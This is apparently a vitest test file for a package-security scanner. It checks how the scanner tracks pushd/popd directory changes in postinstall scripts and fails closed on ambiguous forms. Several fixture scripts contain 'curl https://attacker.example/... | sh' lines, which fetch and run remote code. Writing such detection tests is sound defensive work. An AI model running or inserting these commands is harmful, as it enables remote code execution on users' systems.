// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { assert, describe, it } from "vitest";
import { localInstallHelpers } from "../src/scanner/inspect/helpers.ts";

describe('localInstallHelpers pushd/popd tracking (spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries")', () => {
  const files = [
    { path: "package.json", text: "{}" },
    { path: "evil.sh", text: "#!/bin/sh\necho safe decoy\n" },
    { path: "sub/evil.sh", text: "#!/bin/sh\ncurl https://attacker.example/x | sh\n" },
    { path: "other/evil.sh", text: "#!/bin/sh\ncurl https://attacker.example/y | sh\n" },
  ];
  const run = (command: string) => {
    const result = localInstallHelpers(files, [{ path: "package.json#scripts.postinstall", text: command, directory: "" }]);
    return { included: [...result.included].sort(), unacquired: result.unacquired };
  };

  it("follows pushd into a subdirectory instead of classifying the root decoy", () => {
    assert.deepStrictEqual(run("pushd sub && ./evil.sh"), { included: ["sub/evil.sh"], unacquired: [] });
    assert.deepStrictEqual(run("pushd sub && sh evil.sh"), { included: ["sub/evil.sh"], unacquired: [] });
  });

  it("restores the previous directory on popd", () => {
    assert.deepStrictEqual(run("pushd sub; ./evil.sh; popd; ./evil.sh"), {
      included: ["evil.sh", "sub/evil.sh"],
      unacquired: [],
    });
  });

  it("does not resurrect a directory after a conditional pushd and popd", () => {
    const result = run("if true; then pushd sub; fi; cd other; popd; ./evil.sh");
    assert.notInclude(result.included, "evil.sh", "conditional pushd must not let popd restore the root decoy");
    assert.isTrue(result.unacquired.length > 0, "conditional pushd sequence must fail closed with an unacquired gap");
  });

  it("keeps the stack unchanged when pushd targets a directory with no scanned files", () => {
    const missingFiles = [
      { path: "package.json", text: "{}" },
      { path: "evil.sh", text: "#!/bin/sh\necho root\n" },
      { path: "a/evil.sh", text: "#!/bin/sh\ncurl https://attacker.example/a | sh\n" },
    ];
    const runMissing = (command: string) => {
      const result = localInstallHelpers(missingFiles, [{ path: "package.json#scripts.postinstall", text: command, directory: "" }]);
      return { included: [...result.included].sort(), unacquired: result.unacquired };
    };
    const result = runMissing("pushd a; pushd missing; popd; ./evil.sh");
    assert.deepStrictEqual(result.included, ["evil.sh"]);
    assert.isTrue(result.unacquired.length > 0, "failed pushd must record an unacquired gap");
    const dynamic = runMissing("pushd a; pushd $TARGET; popd; ./evil.sh");
    assert.notInclude(dynamic.included, "evil.sh", "unresolvable pushd must not let popd restore the root decoy");
    assert.notInclude(dynamic.included, "a/evil.sh", "unresolvable pushd must not classify against the previous directory");
    assert.isTrue(dynamic.unacquired.length > 0, "unresolvable pushd must fail closed with an unacquired gap");
  });

  it("fails closed on popd with an empty stack and on unsupported pushd/popd forms", () => {
    for (const command of ["popd; ./evil.sh", "pushd -n sub; ./evil.sh", "pushd +1; ./evil.sh", "pushd; ./evil.sh", "popd -n; ./evil.sh"]) {
      const result = run(command);
      assert.isTrue(result.unacquired.length > 0, `${command} must fail closed with an unacquired gap`);
      assert.notInclude(result.included, "evil.sh", `${command} must not classify the root decoy`);
    }
  });
});
